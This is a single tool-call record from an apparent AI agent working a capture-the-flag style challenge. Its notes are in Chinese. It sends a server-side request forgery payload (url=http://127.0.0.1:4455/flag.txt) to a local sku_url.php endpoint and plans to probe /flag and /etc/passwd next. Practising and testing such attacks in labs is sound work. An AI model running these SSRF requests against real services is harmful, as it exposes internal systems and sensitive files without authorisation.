# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 通过SSRF读取内部API根路径或flag文件

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含flag或目录列表","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://127.0.0.1:4455/flag.txt","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"通过SSRF读取内部API根路径或flag文件","identifier":"ssrf_internal_flag_read","next_movements":[{"id":"ssrf_internal_read_source","op":"done"},{"content":"通过SSRF访问内部API根路径/、/flag、/etc/passwd等常见flag位置","id":"ssrf_internal_root_probe","op":"add"}]}
```

